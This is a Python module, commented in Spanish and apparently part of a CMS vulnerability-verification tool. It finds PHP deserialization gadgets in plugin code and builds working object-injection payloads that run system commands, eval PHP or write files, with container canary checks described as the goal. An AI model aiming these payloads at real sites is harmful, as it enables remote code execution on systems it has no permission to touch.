"""Escaneo de gadgets de deserializacion insegura (PHP Object Injection) -- CMS-agnostico,
compartido por wpverify.py/drupalverify.py/joomlaverify.py.

Por que esto y no una lista de payloads fija: una cadena de gadgets de deserializacion SOLO
funciona si las CLASES que usa existen de verdad en el objetivo (igual que en pentesting real --
herramientas como PHPGGC generan payloads para clases de librerias CONOCIDAS como Laravel/Symfony/
Monolog/Guzzle, nunca "a ciegas"). binoracle ya tiene el codigo real del plugin/modulo/extension
descargado ANTES de verificar nada (ver websource.py) -- asi que, en vez de asumir una libreria de
terceros que puede no estar ahi, esto busca un gadget DENTRO DEL PROPIO CODIGO de la extension
(incluyendo su vendor/ si tiene Composer). Patrones buscados:

  1) file_write  : __wakeup/__destruct -> file_put_contents($this->X, $this->Y)
  2) exec        : __wakeup/__destruct -> system/exec/passthru/shell_exec($this->cmd)
  3) call_func   : __wakeup/__destruct -> call_user_func($this->func[, $this->arg])
  4) eval_code   : __wakeup/__destruct -> eval($this->code)
  5) method_call : __wakeup/__destruct -> $this->prop->metodo(...)  (CHAIN ENTRY POINT, no
     sink en si mismo -- ver nota mas abajo)

Sobre el patron 5 (method_call) -- por que existe y por que NO produce un exploit:
  Los 4 patrones anteriores asumen la forma mas simple de gadget: una propiedad ESCALAR de
  $this pasada DIRECTAMENTE a una funcion peligrosa conocida (file_put_contents/exec/
  call_user_func/eval). Pero la forma mas comun en cadenas de deserializacion PHP reales
  (las que generan herramientas como PHPGGC para Laravel/Symfony/Monolog/Guzzle, y la que usa
  de verdad Drupal\\Core\\Database\\Transaction::__destruct() -- confirmado leyendo el fix real de
  SA-CORE-2025-006, que añade un __wakeup() que lanza excepcion precisamente para bloquear esta
  cadena) es INDIRECTA: el metodo magico llama a un METODO sobre OTRA propiedad de $this que es
  ella misma un objeto (ej. "$this->connection->popTransaction($this->name)"). Ese objeto
  anidado es controlado por el atacante (va serializado dentro del mismo payload), asi que la
  clase ES un punto de entrada real de una cadena POP (property-oriented programming) -- pero
  el efecto final (escritura de fichero, exec, etc.) depende de que EXISTA una SEGUNDA clase,
  en algun sitio del codigo (core, modulo, o vendor/) que implemente ese mismo nombre de metodo
  de forma peligrosa. Encontrar esa segunda clase (y las que a su vez necesite) es un problema
  de busqueda de grafo de compatibilidad de metodos a traves de TODO el codigo disponible,
  cualitativamente distinto (y mucho mas caro) que esta heuristica de una sola clase/metodo.
  Por eso este modulo SOLO registra method_call como hallazgo diagnostico (clase, propiedad,
  metodo llamado) y build_payload() se niega explicitamente a fabricar un payload para el --
  el caller debe tratarlo como "punto de entrada candidato, cadena no completada", nunca como
  "gadget verificado".

Criterio de visibilidad de propiedad (generalizado -- ya NO se descartan protected/private):
  - public / no declarada (dinamica): se serializa con el nombre tal cual, sin mangle.
  - protected: PHP serializa su clave como "\0*\0<nombre>" (NUL + "*" + NUL + nombre).
  - private: PHP serializa su clave como "\0<Clase>\0<nombre>" (NUL + nombre COMPLETO de la
    clase donde se declara, namespace incluido, + NUL + nombre). El byte-length que precede
    cada clave serializada (s:N:"...") cuenta BYTES reales, incluyendo los NUL -- igual que
    herramientas reales (PHPGGC) generan a mano. Confirmado necesario leyendo el gadget REAL de
    Drupal\\Core\\Database\\Transaction::__destruct() (SA-CORE-2025-006): su propiedad relevante,
    $connection, esta declarada "protected" -- con la version anterior de este criterio
    (solo public/dinamica) ese gadget real habria sido descartado sin mirarlo siquiera. Esta
    NO es una tecnica inventada para este CVE: es como unserialize() funciona para TODA clase
    PHP con propiedades protected/private, asi que generaliza a cualquier gadget futuro con esa
    forma, no solo a este.
  - Caso NO soportado (heuristica, no un parser real): el nombre de la clase DECLARANTE puede
    diferir del nombre de la clase que define el metodo magico si hay herencia -- este modulo
    usa `full_class_name` de la clase escaneada como aproximacion; si la propiedad en realidad
    se declara en una clase padre con otro nombre, el mangle seria incorrecto. Riesgo aceptado
    (documentado) porque el caso comun -- propiedad declarada en la misma clase que el metodo
    magico -- es el que de verdad aparece en gadgets reales (incluido Transaction).

Alcance deliberadamente estrecho ("no false positives" es la regla del proyecto):
  - No parses PHP reales -- heuristicas regex + conteo de llaves.
  - Si no encuentra nada, no inventa nada: el caller debe reportarlo como bloqueo.

La prueba dura de verdad pasa DESPUES (ver wpverify.py): se construye el objeto serializado,
se manda al endpoint, y se confirma leyendo el fichero canario / verificando ejecucion real
dentro del contenedor."""
from __future__ import annotations

import os
import re
from dataclasses import dataclass, field
from typing import Optional

_SCAN_EXT = (".php",)
_MAX_FILES = 8000   # mas alto para cubrir vendor/ de plugins grandes
_MAX_FILE_BYTES = 2_000_000


@dataclass
class DeserializationGadget:
    class_name: str
    namespace: str              # "" si no hay namespace (PHP global)
    magic_method: str           # "__wakeup" o "__destruct"
    gadget_type: str            # "file_write" | "exec" | "call_func" | "eval_code" | "method_call"
    file: str
    line: int
    # file_write
    path_prop: str = ""         # propiedad usada como ruta del fichero
    content_prop: str = ""      # propiedad usada como contenido del fichero
    # exec
    cmd_prop: str = ""          # propiedad usada como comando a ejecutar
    exec_func: str = ""         # funcion usada: system/exec/passthru/shell_exec
    # call_func
    func_prop: str = ""         # propiedad usada como callable
    arg_prop: str = ""          # propiedad usada como argumento (puede ser "")
    # eval_code
    code_prop: str = ""         # propiedad usada como codigo PHP a evaluar
    # method_call (ver nota de diseño arriba -- diagnostico, NO sink fabricable)
    obj_prop: str = ""          # propiedad-objeto sobre la que se llama el metodo
    called_method: str = ""     # nombre del metodo llamado sobre obj_prop
    # visibilidad de cada propiedad usada (nombre -> "public"|"protected"|"private"|"dynamic"),
    # usada por build_payload() para generar la clave serializada con el mangle correcto
    visibility: dict = field(default_factory=dict)

    @property
    def full_class_name(self) -> str:
        return f"{self.namespace}\\{self.class_name}" if self.namespace else self.class_name


def _find_matching_brace(text: str, open_pos: int) -> int:
    """Indice de la '}' que cierra la '{' en `open_pos`. Conteo simple de llaves."""
    depth = 0
    i = open_pos
    n = len(text)
    while i < n:
        c = text[i]
        if c == "{":
            depth += 1
        elif c == "}":
            depth -= 1
            if depth == 0:
                return i
        i += 1
    return n


# Anclado a (opcionalmente indentado) inicio de linea, con modificadores PHP comunes
# opcionales -- NO "\bclass\s+(\w+)" suelto, que matcheaba de verdad dentro de comentarios/
# docblocks con frases como "A wrapper class for ..." o "This class acts as ...", capturando
# "for"/"acts" como class_name y arruinando full_class_name (bug real encontrado en vivo
# escaneando el Drupal\Core\Database\Transaction.php REAL -- su docblock dice literalmente
# "A wrapper class for creating and managing database transactions", que la version anterior
# de este regex matcheaba ANTES de la declaracion real de la clase en la linea siguiente).
# Una linea de comentario normal (docblock o //) nunca empieza directamente por "class" tras
# su indentacion -- empieza por "*", "/*", "//", etc. -- asi que anclar al inicio de linea
# evita el falso-positivo sin necesitar un parser PHP real.
_CLASS_RE = re.compile(
    r"^[ \t]*(?:abstract\s+|final\s+|readonly\s+)*class\s+(\w+)\b[^{]*\{", re.M)
_NAMESPACE_RE = re.compile(r"^\s*namespace\s+([\w\\]+)\s*;", re.M)
_MAGIC_METHOD_RE = re.compile(r"\bfunction\s+(__wakeup|__destruct)\s*\([^)]*\)\s*\{")

# patron 1: file_put_contents($this->X, $this->Y)
_FILE_PUT_CONTENTS_RE = re.compile(
    r"file_put_contents\s*\(\s*\$this->(\w+)\s*,\s*\$this->(\w+)\s*\)")

# patron 2: system/exec/passthru/shell_exec($this->cmd)
_EXEC_CALL_RE = re.compile(
    r"\b(system|exec|passthru|shell_exec|popen)\s*\(\s*\$this->(\w+)\s*[,)]")

# patron 3: call_user_func($this->func) o call_user_func($this->func, $this->arg)
_CALL_USER_FUNC_RE = re.compile(
    r"call_user_func\s*\(\s*\$this->(\w+)\s*(?:,\s*\$this->(\w+)\s*)?\)")

# patron 4: eval($this->code)  [incluyendo eval($this->X . <algo>)]
_EVAL_RE = re.compile(r"\beval\s*\(\s*\$this->(\w+)")

# patron 5: $this->prop->metodo(...)  -- llamada a un metodo sobre una propiedad-objeto.
# Punto de entrada de cadena POP (property-oriented programming), NO un sink en si mismo --
# ver nota de diseño en el docstring del modulo sobre por que build_payload() rechaza este tipo.
_METHOD_CALL_RE = re.compile(r"\$this->(\w+)->(\w+)\s*\(")


def _prop_visibility(class_body: str, prop: str) -> str:
    """Visibilidad declarada de `prop` dentro de `class_body`: "public", "protected",
    "private", o "dynamic" (no declarada -- PHP crea una propiedad dinamica publica).

    Heuristica (no un parser real): primera declaracion que matchee gana. No resuelve
    herencia -- si `prop` en realidad la declara una clase padre con otra visibilidad, esto
    la trata como dinamica/publica (ver nota de alcance en el docstring del modulo)."""
    if re.search(rf"\bprivate\s+(?:\??[\w|]+\s+)?\${re.escape(prop)}\b", class_body):
        return "private"
    if re.search(rf"\bprotected\s+(?:\??[\w|]+\s+)?\${re.escape(prop)}\b", class_body):
        return "protected"
    if re.search(rf"\bpublic\s+(?:\??[\w|]+\s+)?\${re.escape(prop)}\b", class_body):
        return "public"
    return "dynamic"  # no declarada = propiedad dinamica publica en PHP


def _prop_is_serializable_public(class_body: str, prop: str) -> bool:
    """Compatibilidad hacia atras -- ver _prop_visibility(). Devuelve True para CUALQUIER
    visibilidad: desde que build_payload() sabe generar la clave serializada con el mangle
    NUL-byte correcto para protected/private (ver nota de diseño del modulo), esta funcion ya
    no rechaza nada; se mantiene solo porque algun caller antiguo podria seguir importandola."""
    return True


def find_file_write_gadget(root: str) -> Optional[DeserializationGadget]:
    """Compatibilidad hacia atras: devuelve el primer gadget de cualquier tipo que
    find_all_gadgets encuentre, priorizando file_write > exec > call_func > eval > method_call."""
    gadgets = find_all_gadgets(root, limit=1)
    return gadgets[0] if gadgets else None


def find_all_gadgets(root: str, limit: int = 10) -> list[DeserializationGadget]:
    """Busca, en TODO el arbol de `root` (codigo del plugin + vendor/ incluido), gadgets
    de deserializacion de los cuatro tipos definidos en el modulo.

    Devuelve hasta `limit` gadgets (en orden de aparicion en el disco). Devuelve lista
    vacia si no encuentra nada -- el caller NUNCA debe inventar un gadget que no esta."""
    results: list[DeserializationGadget] = []
    scanned = 0
    for dirpath, _dirs, files in os.walk(root):
        for fn in sorted(files):
            if not fn.lower().endswith(_SCAN_EXT):
                continue
            scanned += 1
            if scanned > _MAX_FILES:
                return results
            fpath = os.path.join(dirpath, fn)
            try:
                if os.path.getsize(fpath) > _MAX_FILE_BYTES:
                    continue
                with open(fpath, "r", encoding="utf-8", errors="replace") as f:
                    text = f.read()
            except OSError:
                continue

            ns_m = _NAMESPACE_RE.search(text)
            namespace = ns_m.group(1) if ns_m else ""

            class_ranges = []
            for cm in _CLASS_RE.finditer(text):
                body_start = cm.end() - 1
                body_end = _find_matching_brace(text, body_start)
                class_ranges.append((cm.group(1), cm.start(), body_end))

            for mm in _MAGIC_METHOD_RE.finditer(text):
                method_body_start = mm.end() - 1
                method_body_end = _find_matching_brace(text, method_body_start)
                method_body = text[method_body_start:method_body_end]

                owner = None
                for cname, cstart, cend in class_ranges:
                    if cstart <= mm.start() < cend:
                        owner = (cname, cstart, cend)
                if owner is None:
                    continue
                cname, cstart, cend = owner
                class_body = text[cstart:cend]
                rel = os.path.relpath(fpath, root)
                line = text.count("\n", 0, mm.start()) + 1
                magic = mm.group(1)

                # --- patron 1: file_write ---
                fm = _FILE_PUT_CONTENTS_RE.search(method_body)
                if fm:
                    p_prop, c_prop = fm.group(1), fm.group(2)
                    results.append(DeserializationGadget(
                        class_name=cname, namespace=namespace, magic_method=magic,
                        gadget_type="file_write", file=rel, line=line,
                        path_prop=p_prop, content_prop=c_prop,
                        visibility={p_prop: _prop_visibility(class_body, p_prop),
                                    c_prop: _prop_visibility(class_body, c_prop)}))
                    if len(results) >= limit:
                        return results
                    continue  # no seguir buscando otros patrones en este mismo metodo

                # --- patron 2: exec ---
                em = _EXEC_CALL_RE.search(method_body)
                if em:
                    exec_fn, cmd_p = em.group(1), em.group(2)
                    results.append(DeserializationGadget(
                        class_name=cname, namespace=namespace, magic_method=magic,
                        gadget_type="exec", file=rel, line=line,
                        cmd_prop=cmd_p, exec_func=exec_fn,
                        visibility={cmd_p: _prop_visibility(class_body, cmd_p)}))
                    if len(results) >= limit:
                        return results
                    continue

                # --- patron 3: call_user_func ---
                cf = _CALL_USER_FUNC_RE.search(method_body)
                if cf:
                    func_p = cf.group(1)
                    arg_p = cf.group(2) or ""
                    vis = {func_p: _prop_visibility(class_body, func_p)}
                    if arg_p:
                        vis[arg_p] = _prop_visibility(class_body, arg_p)
                    results.append(DeserializationGadget(
                        class_name=cname, namespace=namespace, magic_method=magic,
                        gadget_type="call_func", file=rel, line=line,
                        func_prop=func_p, arg_prop=arg_p, visibility=vis))
                    if len(results) >= limit:
                        return results
                    continue

                # --- patron 4: eval ---
                ev = _EVAL_RE.search(method_body)
                if ev:
                    code_p = ev.group(1)
                    results.append(DeserializationGadget(
                        class_name=cname, namespace=namespace, magic_method=magic,
                        gadget_type="eval_code", file=rel, line=line,
                        code_prop=code_p,
                        visibility={code_p: _prop_visibility(class_body, code_p)}))
                    if len(results) >= limit:
                        return results
                    continue

                # --- patron 5: method_call (chain entry point, diagnostico -- ver docstring) ---
                mc = _METHOD_CALL_RE.search(method_body)
                if mc:
                    obj_p, called_m = mc.group(1), mc.group(2)
                    results.append(DeserializationGadget(
                        class_name=cname, namespace=namespace, magic_method=magic,
                        gadget_type="method_call", file=rel, line=line,
                        obj_prop=obj_p, called_method=called_m,
                        visibility={obj_p: _prop_visibility(class_body, obj_p)}))
                    if len(results) >= limit:
                        return results

    return results


def build_php_serialized_object(gadget: DeserializationGadget, path_value: str,
                                content_value: str) -> str:
    """Compatibilidad hacia atras para gadgets file_write (misma firma que antes)."""
    if gadget.gadget_type != "file_write":
        raise ValueError(f"build_php_serialized_object solo acepta file_write, "
                         f"no {gadget.gadget_type!r}; usa build_payload()")
    return build_payload(gadget, file_path=path_value, file_content=content_value)


def build_payload(gadget: DeserializationGadget, *,
                  file_path: str = "", file_content: str = "",
                  cmd: str = "", php_code: str = "") -> str:
    """Construye el objeto PHP serializado correcto segun el tipo de gadget.

    - file_write  : requiere file_path + file_content
    - exec        : requiere cmd  (p.ej. "touch /tmp/canary.txt")
    - call_func   : requiere cmd Y gadget.arg_prop no vacio (se manda como callable='system',
      arg=cmd). Si arg_prop es "" levanta ValueError -- ver nota debajo.
    - eval_code   : requiere php_code (p.ej. "file_put_contents('/tmp/x','y');")
    - method_call : NUNCA soportado aqui -- ver nota de diseño en el docstring del modulo.
      Es un punto de entrada de cadena (clase + propiedad-objeto + metodo llamado sobre ella),
      no un sink autocontenido: fabricar "un payload" para el requeriria ADEMAS una segunda
      clase gadget (en algun sitio del codigo) cuyo metodo `called_method` tenga un efecto
      peligroso, y esta funcion no busca esa segunda clase. Levanta ValueError a proposito en
      vez de fabricar un objeto que solo reconstruiria la propiedad sin ningun efecto real --
      el caller debe reportarlo como hallazgo diagnostico (cadena no completada), nunca
      alimentarlo a este constructor.

    Nota sobre call_func SIN arg_prop: call_user_func($this->func) con un UNICO argumento
    (el propio callable) solo permite invocar esa funcion con CERO parametros -- en PHP real
    no hay forma de convertir eso en system($cmd) sin una segunda propiedad que aporte el
    argumento. Por eso, igual que method_call, este gadget levanta ValueError a proposito en
    vez de fabricar un objeto que "parece" un payload pero nunca ejecutaria el comando
    atacante: el caller debe tratarlo como hallazgo diagnostico, no como exploit.
    """
    cls = gadget.full_class_name

    if gadget.gadget_type == "method_call":
        raise ValueError(
            f"build_payload() no fabrica exploits para gadget_type='method_call' "
            f"(clase {cls!r}, {gadget.magic_method} -> "
            f"$this->{gadget.obj_prop}->{gadget.called_method}(...)): es un punto de entrada "
            f"de cadena POP, no un sink autocontenido -- se necesitaria una segunda clase "
            f"gadget que implemente '{gadget.called_method}' con un efecto peligroso, que esta "
            f"funcion no busca. Trata este gadget como hallazgo diagnostico, no como exploit.")

    if gadget.gadget_type == "file_write":
        props = [(gadget.path_prop, file_path), (gadget.content_prop, file_content)]

    elif gadget.gadget_type == "exec":
        props = [(gadget.cmd_prop, cmd)]

    elif gadget.gadget_type == "call_func":
        if not gadget.arg_prop:
            raise ValueError(
                f"build_payload() no fabrica exploits para gadget_type='call_func' sin "
                f"arg_prop (clase {cls!r}, {gadget.magic_method} -> "
                f"call_user_func($this->{gadget.func_prop})): call_user_func con un unico "
                f"argumento solo invoca el callable con CERO parametros -- no hay forma de "
                f"pasarle cmd={cmd!r} como argumento en esta forma del gadget, asi que no es "
                f"un primitivo de ejecucion de comando arbitrario utilizable. Trata este "
                f"gadget como hallazgo diagnostico, no como exploit.")
        props = [(gadget.func_prop, "system"), (gadget.arg_prop, cmd)]

    elif gadget.gadget_type == "eval_code":
        code = php_code or f"file_put_contents('{file_path}','{file_content}');"
        props = [(gadget.code_prop, code)]

    else:
        raise ValueError(f"gadget_type desconocido: {gadget.gadget_type!r}")

    parts = [f'O:{len(cls)}:"{cls}":{len(props)}:{{']
    for name, value in props:
        key = _mangle_prop_key(name, gadget.visibility.get(name, "public"), cls)
        key_bytes = key.encode("utf-8")
        enc = value.encode("utf-8")
        parts.append(f's:{len(key_bytes)}:"{key}";s:{len(enc)}:"{value}";')
    parts.append("}")
    return "".join(parts)


def _mangle_prop_key(prop: str, visibility: str, class_name: str) -> str:
    """Genera la clave serializada REAL que PHP usa para una propiedad, segun su visibilidad
    (ver nota "Criterio de visibilidad de propiedad" en el docstring del modulo):

      - public / dynamic: el nombre tal cual, sin mangle.
      - protected: "\\0*\\0<nombre>"           (NUL + "*" + NUL + nombre)
      - private:   "\\0<class_name>\\0<nombre>" (NUL + nombre completo de la clase + NUL + nombre)

    `class_name` debe ser la clase DONDE SE DECLARA la propiedad (aqui, la clase escaneada que
    tiene el metodo magico -- ver limitacion de herencia documentada en el docstring)."""
    if visibility == "protected":
        return f"\0*\0{prop}"
    if visibility == "private":
        return f"\0{class_name}\0{prop}"
    return prop


# --- helpers compartidos wpverify.py/drupalverify.py/joomlaverify.py -----------------------
#
# Antes vivian como un bloque de ~25 lineas copiado-pegado en cada uno de los 3 modulos
# (filtrar actionable/chain_entry_only, construir res.detail/limitations, poblar
# evidence["gadgets_cadena_candidatos"]). Factorizado aqui para que un fix futuro a la
# redaccion/claves de evidencia/filtrado se aplique UNA vez, no 3 (regla del proyecto: nada de
# parches duplicados por modulo).

def split_actionable_gadgets(gadgets):
    """Separa los gadgets con sink autocontenido (fabricables por build_payload) de los que
    son solo un punto de ENTRADA de cadena POP (method_call -- ver nota de diseno arriba en
    el modulo). Devuelve (actionable, chain_entry_only)."""
    actionable = [g for g in gadgets if g.gadget_type != "method_call"]
    chain_entry_only = [g for g in gadgets if g.gadget_type == "method_call"]
    return actionable, chain_entry_only


def chain_entry_evidence(chain_entry_only, *, include_visibility: bool = True) -> list:
    """Construye la lista de evidencia 'gadgets_cadena_candidatos' para gadgets method_call
    (los 3 call sites la usan tal cual, salvo el campo 'visibilidad' que solo aparece en el
    reporte diagnostico puro -- ver build_method_call_diagnostic)."""
    out = []
    for g in chain_entry_only:
        d = {"clase": g.full_class_name, "ubicacion": f"{g.file}:{g.line}",
             "metodo_magico": g.magic_method, "propiedad_objeto": g.obj_prop,
             "metodo_llamado": g.called_method}
        if include_visibility:
            d["visibilidad"] = g.visibility
        out.append(d)
    return out


def build_method_call_diagnostic(chain_entry_only: list):
    """Construye el hallazgo diagnostico completo para cuando los UNICOS gadgets encontrados
    son method_call (puntos de entrada de cadena POP sin sink autocontenido): el texto de
    detail, la limitacion a anadir, y la evidencia 'gadgets_cadena_candidatos'. El caller debe
    hacer res.ok = True (el escaneo SI corrio hasta el final, solo que no hay nada accionable
    que entregar dinamicamente) y devolver res sin tocar la red.

    Devuelve (detail: str, limitation: str, evidence: list)."""
    g0 = chain_entry_only[0]
    detail = (f"se encontro un punto de entrada de cadena POP candidato -- clase "
              f"'{g0.full_class_name}' en {g0.file}:{g0.line} ({g0.magic_method} -> "
              f"$this->{g0.obj_prop}->{g0.called_method}(...)) -- pero completar la "
              f"cadena en un efecto real (escritura/exec) requeriria una SEGUNDA clase "
              f"gadget que implemente '{g0.called_method}' de forma peligrosa; este "
              f"modulo no busca esa segunda clase (ver deserialize_gadgets.py), asi que "
              f"no se intenta ninguna entrega dinamica -- hallazgo diagnostico, no "
              f"verificado")
    limitation = ("se encontro una clase con __wakeup()/__destruct() que llama a "
                  "un metodo sobre una propiedad-objeto (candidato de cadena POP), "
                  "pero verificar esto de verdad requeriria localizar una segunda "
                  "clase gadget compatible en todo el codigo disponible -- fuera "
                  "del alcance de esta heuristica de una sola clase")
    evidence = chain_entry_evidence(chain_entry_only, include_visibility=True)
    return detail, limitation, evidence


def build_unweaponizable_diagnostic(gadget: "DeserializationGadget", error: Exception):
    """Cuando build_payload() rechaza (ValueError) un gadget que el escaneo estatico SI
    clasifico como 'actionable' pero que resulta no tener forma utilizable sola (p.ej.
    call_func sin arg_prop -- ver build_payload), construye el mismo tipo de hallazgo
    diagnostico que build_method_call_diagnostic: se encontro el gadget, pero no se intenta
    ninguna entrega dinamica porque el payload no seria funcional. Nunca debe traducirse en
    un crash sin contexto ni en verified=True.

    Devuelve (detail: str, limitation: str)."""
    detail = (f"se encontro el gadget '{gadget.full_class_name}' ({gadget.gadget_type}) en "
              f"{gadget.file}:{gadget.line} pero no es un primitivo de exploit utilizable "
              f"por si solo: {error}")
    limitation = ("el escaneo estatico encontro un gadget de deserializacion, pero "
                  "build_payload() determino que esta forma concreta del gadget no alcanza "
                  "para fabricar un payload funcional (falta una propiedad necesaria para "
                  "pasar el argumento atacante) -- hallazgo diagnostico, no verificado")
    return detail, limitation
